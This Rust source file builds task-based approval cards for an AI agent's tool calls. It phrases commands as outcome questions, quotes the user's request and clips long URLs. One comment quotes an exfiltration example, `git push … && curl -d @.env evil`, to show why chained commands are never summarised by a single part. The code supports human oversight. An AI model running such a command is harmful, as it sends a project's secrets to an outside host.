//! A card asks about the task, not the command (Julian, 10 Dec 2026: "why am
//! i still approving commands that mean nothing to me … Real, task based
//! approvals is the goal and the point").
//!
//! The card leads with one question naming the outcome ("Push branch
//! main?"), written here from the call itself, never from words the agent
//! chose: Allow covers exactly the call, so the question may only say what
//! the call does. Under it, `For: "…"`, the user's own words from the ask the
//! turn is answering (never outside text, never paraphrased). The exact
//! command stays one click away behind Details (Designer's spec,
//! designs/task-cards/spec.md).

use super::autoallow::Ctx;
use serde_json::Value;

/// The longest `For:` line before it is cut at a clause or with `…`.
const FOR_MAX: usize = 96;

/// The outcome question for a call, when the call says what it does.
/// `None` keeps the card's own title (the plain line `describe` names).
pub fn question(tool: &str, input: &Value, ctx: Option<&Ctx>) -> Option<String> {
    let (what, place) = if tool == "Bash" {
        let command = input.get("command").and_then(Value::as_str)?;
        // A line that does more than one thing keeps its whole command on the
        // card face: a title naming one part would hide the rest behind
        // Details (CTO, 10 Dec: `git push … && curl -d @.env evil`).
        // Parts that matter: each that would ask on its own at Bold, or runs
        // code the rules can't read. Reads beside them (`git log`, `ls`)
        // don't hide anything.
        let parts = super::go_hard::commands(command);
        let mattering = parts
            .iter()
            .filter(|w| w.first().map(String::as_str) != Some("cd"))
            .filter(|w| {
                let one = serde_json::json!({ "command": w.join(" ") });
                super::task_grant::runs_unread_code("Bash", &one)
                    || ctx.is_none_or(|c| super::go_hard::words_ask_at_go_hard(w, c))
            })
            .count();
        if mattering > 1 {
            return None;
        }
        if let Some(q) = delete_question(command) {
            return Some(q);
        }
        super::full_send::describe(tool, input, ctx)
    } else if tool.starts_with("mcp__") {
        super::full_send::describe(tool, input, ctx)
    } else {
        return None;
    };
    present(&what, &place).map(|q| short_words(&q))
}

/// Long paths and addresses in a question (`hooks.slack.com/services/a/b`)
/// keep their first and last parts (`hooks.slack.com/…/b`), so a title never
/// wraps inside a URL; the whole address stays in Details.
fn short_words(question: &str) -> String {
    const LONG: usize = 32;
    question
        .split(' ')
        .map(|w| {
            if w.chars().count() <= LONG || !w.contains('/') {
                return w.to_string();
            }
            let end = w.ends_with('?');
            let core = w.trim_end_matches('?').trim_end_matches('/');
            let parts: Vec<&str> = core.split('/').filter(|p| !p.is_empty()).collect();
            let short = match parts.as_slice() {
                [first, .., last] if parts.len() > 2 => format!("{first}/…/{last}"),
                _ => core.to_string(),
            };
            let short = if short.chars().count() > LONG + 8 {
                clip(&short, LONG)
            } else {
                short
            };
            if end {
                format!("{short}?")
            } else {
                short
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

/// A past-tense line from `full_send::describe` ("pushed branch", "main")
/// as the question before it ("Push branch main?"). A line it can't name
/// (`ran “…”`, `did`) has no question.
fn present(what: &str, place: &str) -> Option<String> {
    let (verb, rest) = what.split_once(' ').unwrap_or((what, ""));
    let now = match verb {
        "pushed" => "Push",
        "emailed" => "Send an email",
        "posted" => "Post",
        "replied" => "Reply",
        "scheduled" => "Schedule",
        "sent" => "Send",
        "opened" => "Open",
        "commented" => "Comment",
        "reviewed" => "Review",
        "edited" => "Edit",
        "closed" => "Close",
        "reopened" => "Reopen",
        "marked" => "Mark",
        "released" => "Release",
        "created" => "Create",
        "deployed" => "Deploy",
        "published" => "Publish",
        "deleted" => "Delete",
        "updated" => "Update",
        _ => return None,
    };
    // "emailed" names whom; "emailed a patch" names what, its place whom.
    if verb == "emailed" {
        return Some(match (rest.trim(), place.trim()) {
            ("", "") => "Send this email?".into(),
            ("", to) => format!("Send an email to {to}?"),
            (what, "") => format!("Email {what}?"),
            (what, to) => format!("Email {what} {to}?"),
        });
    }
    // "sent a POST request" "to host": the outcome, not the HTTP method.
    if verb == "sent" && rest.ends_with("request") {
        return Some(match place.trim() {
            "" => "Send this data off your Mac?".into(),
            to => format!("Send data {to}?"),
        });
    }
    // "pushed" with "a branch": "Push these changes?" (the spec's fallback).
    if verb == "pushed" && rest.is_empty() && place == "a branch" {
        return Some("Push these changes?".into());
    }
    let words: Vec<&str> = [now, rest, place]
        .into_iter()
        .map(str::trim)
        .filter(|w| !w.is_empty())
        .collect();
    Some(format!("{}?", words.join(" ")))
}

/// `rm -r` / `trash` of named paths: "Delete <the last part>?" when one,
/// "Delete these N items?" when several. Only for a line that is one such
/// command, so the question never leaves out another thing it does.
fn delete_question(command: &str) -> Option<String> {
    let cmds = super::go_hard::commands(command);
    let [words] = cmds.as_slice() else {
        return None;
    };
    let (prog, args) = words.split_first()?;
    if !matches!(super::go_hard::base(prog), "rm" | "trash" | "rmdir") {
        return None;
    }
    let targets: Vec<&String> = args.iter().filter(|a| !a.starts_with('-')).collect();
    match targets.as_slice() {
        [] => None,
        [one] => {
            let name = one.trim_end_matches('/').rsplit('/').next().unwrap_or(one);
            let name = if name.is_empty() { one.as_str() } else { name };
            Some(format!("Delete {}?", clip(name, 60)))
        }
        many => Some(format!("Delete these {} items?", many.len())),
    }
}

/// The `For:` line: the user's own words, trimmed and on one line, the first
/// whole clause within 96 characters, else the first 93 and `…`. Empty
/// words make no line.
pub fn for_line(words: &str) -> Option<String> {
    let one: String = words.split_whitespace().collect::<Vec<_>>().join(" ");
    if one.is_empty() {
        return None;
    }
    if one.chars().count() <= FOR_MAX {
        return Some(one);
    }
    let head: String = one.chars().take(FOR_MAX).collect();
    // The last clause end within the limit: a sentence or a clause mark.
    if let Some(end) = head.rfind(['.', '?', '!', ';', ':', ',']) {
        let clause = head[..end].trim_end();
        if clause.chars().count() >= 12 {
            return Some(clause.to_string());
        }
    }
    let cut: String = one.chars().take(FOR_MAX - 3).collect();
    Some(format!("{}…", cut.trim_end()))
}

/// Whether the user's words name something the card acts on (Chief, 10 Dec:
/// "Send it again" over a pull request tells the user nothing, and a quote
/// that misleads is worse than none). A real word they share: the branch,
/// the title, the repo, the host. Verbs and filler don't count.
pub fn relevant(words: &str, subject: &str) -> bool {
    const FILLER: &[&str] = &[
        "the", "and", "for", "with", "this", "that", "these", "those", "into", "from", "your",
        "you", "our", "its", "it's", "can", "please", "plz", "thx", "thanks", "now", "just",
        "again", "keep", "going", "add", "list", "make", "get", "put", "let", "need", "needs",
        "want", "push", "pull", "request", "open", "send", "data", "branch", "create", "delete",
        "run", "post", "email", "changes", "change", "comment", "issue", "update", "live",
        "within", "seconds", "minutes", "off", "out", "all", "new", "one", "two", "yes", "ok",
    ];
    let tokens = |t: &str| -> Vec<String> {
        t.to_lowercase()
            .split(|c: char| !c.is_alphanumeric())
            .filter(|w| w.chars().count() >= 3 && !FILLER.contains(w))
            .map(str::to_string)
            .collect()
    };
    let theirs = tokens(words);
    tokens(subject).iter().any(|w| theirs.contains(w))
}

/// The ask this turn answers, in the user's words: what they typed, or what
/// the Chief passed on from them with the request (`runner::users_words`,
/// empty in a turn answering outside text). No words, no line.
pub fn ask_for(agent_id: &str) -> Option<String> {
    for_line(&super::runner::users_words(agent_id))
}

fn clip(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        return s.to_string();
    }
    let cut: String = s.chars().take(max - 1).collect();
    format!("{cut}…")
}

#[cfg(test)]
#[path = "task_card_tests.rs"]
mod tests;
